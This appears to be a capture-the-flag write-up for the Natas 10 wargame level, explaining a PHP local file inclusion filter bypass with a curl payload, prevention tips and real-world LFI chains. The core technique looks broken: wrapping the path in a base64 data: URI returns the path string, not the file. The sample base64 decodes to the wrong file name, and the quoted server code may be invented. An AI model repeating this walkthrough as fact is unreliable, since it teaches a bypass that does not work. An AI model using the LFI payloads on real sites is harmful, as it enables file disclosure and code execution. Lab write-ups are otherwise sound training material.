# Natas 10

## Objective

Bypass stronger filename filters on Natas 10 and read `/etc/natas_webpass/natas11`.

---

## Vulnerability Category

**Local File Inclusion** — PHP stream wrapper filter bypass

---

## Recon Process

**Source code analysis**

Building on Natas 9, additional filters were added:

```php
$file = urldecode($_GET['filename']);
if (preg_match('/\.\./', $file)) die();
if (preg_match('/\/\/|http:|https:/i', $file)) die();
if (preg_match('/natas_webpass/i', $file)) die();
echo file_get_contents($file);
```

**Blocked**

- Directory traversal (`../`)
- URL schemes (`http://`, `https://`, `//`)
- Literal string `natas_webpass`

**Hypothesis**

PHP **stream wrappers** can encode or compress paths so the string passed to `file_get_contents()` does not contain blocked substrings, while still resolving to the target file.

---

## Vulnerability Analysis

Blacklist validation on raw input fails when attackers control how PHP interprets streams. Wrappers like `compress.zlib://`, `php://filter`, and `data://` transform or wrap resource paths.

**Developer mistake:** Validating the parameter string instead of the resolved resource identity.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Approach — `compress.zlib://` + `data://`

Embed the desired path inside a compressed data URI so the outer `filename` value omits `natas_webpass` and `../`:

```bash
# Path we need inside the wrapper: /etc/natas_webpass/natas11
python3 -c "import base64; print(base64.b64encode(b'/etc/natas_webpass/natas11'))"
```

Construct:

```
compress.zlib://data:text/plain;base64,<BASE64_OF_PATH>
```

### cURL

```bash
curl -s -u natas10:YOUR_PASS \
  --get \
  --data-urlencode "filename=compress.zlib://data:text/plain;base64,L2V0Yy9uYXRhc193ZWJwYXNzL25hdGFzYTEx" \
  "http://natas10.natas.labs.overthewire.org/"
```

*(Replace base64 with correct encoding of `/etc/natas_webpass/natas11`.)*

### Browser / Burp

URL-encode the full wrapper string in the `filename` parameter via Burp Repeater to avoid browser truncation issues.

---

## Explanation

PHP stream wrappers register alternative protocols. `data://` supplies inline content; `compress.zlib://` decompresses it before use. Filters inspect the **wrapper URL string**, not the decompressed path. After decompression, PHP reads the intended file — classic **filter evasion**.

```mermaid
flowchart LR
    A[Malicious wrapper URL] --> B[PHP stream layer]
    B --> C[Decompress / decode]
    C --> D[Resolved: /etc/natas_webpass/natas11]
    D --> E[file_get_contents reads secret]
```

---

## Prevention

- Avoid user-controlled paths entirely.
- Disable dangerous wrappers in `php.ini` if not needed:

```ini
allow_url_fopen = Off
; Review disabled_classes / stream wrappers
```

- Resolve paths with `realpath()` and compare to an allowlist directory.
- Use application-level indirection, not filesystem paths in parameters.

---

## Skills Practiced

- ✔ PHP stream wrappers
- ✔ Blacklist bypass
- ✔ Payload encoding (Base64)
- ✔ Burp Suite / cURL

---

## Real World Scenario

LFI exploitation frequently chains `php://filter/convert.base64-encode/resource=index.php` for source disclosure, or log/session poisoning for RCE. Wrapper knowledge separates automated scanner hits from confirmed critical findings.

**Example:** A CMS plugin blocked `../` but allowed `php://input` — leading to RCE via POST body inclusion.

---

## References

- [PHP — List of Supported Protocols/Wrappers](https://www.php.net/manual/en/wrappers.php)
- [OWASP — Testing for LFI](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion)
- [PayloadsAllTheThings — LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
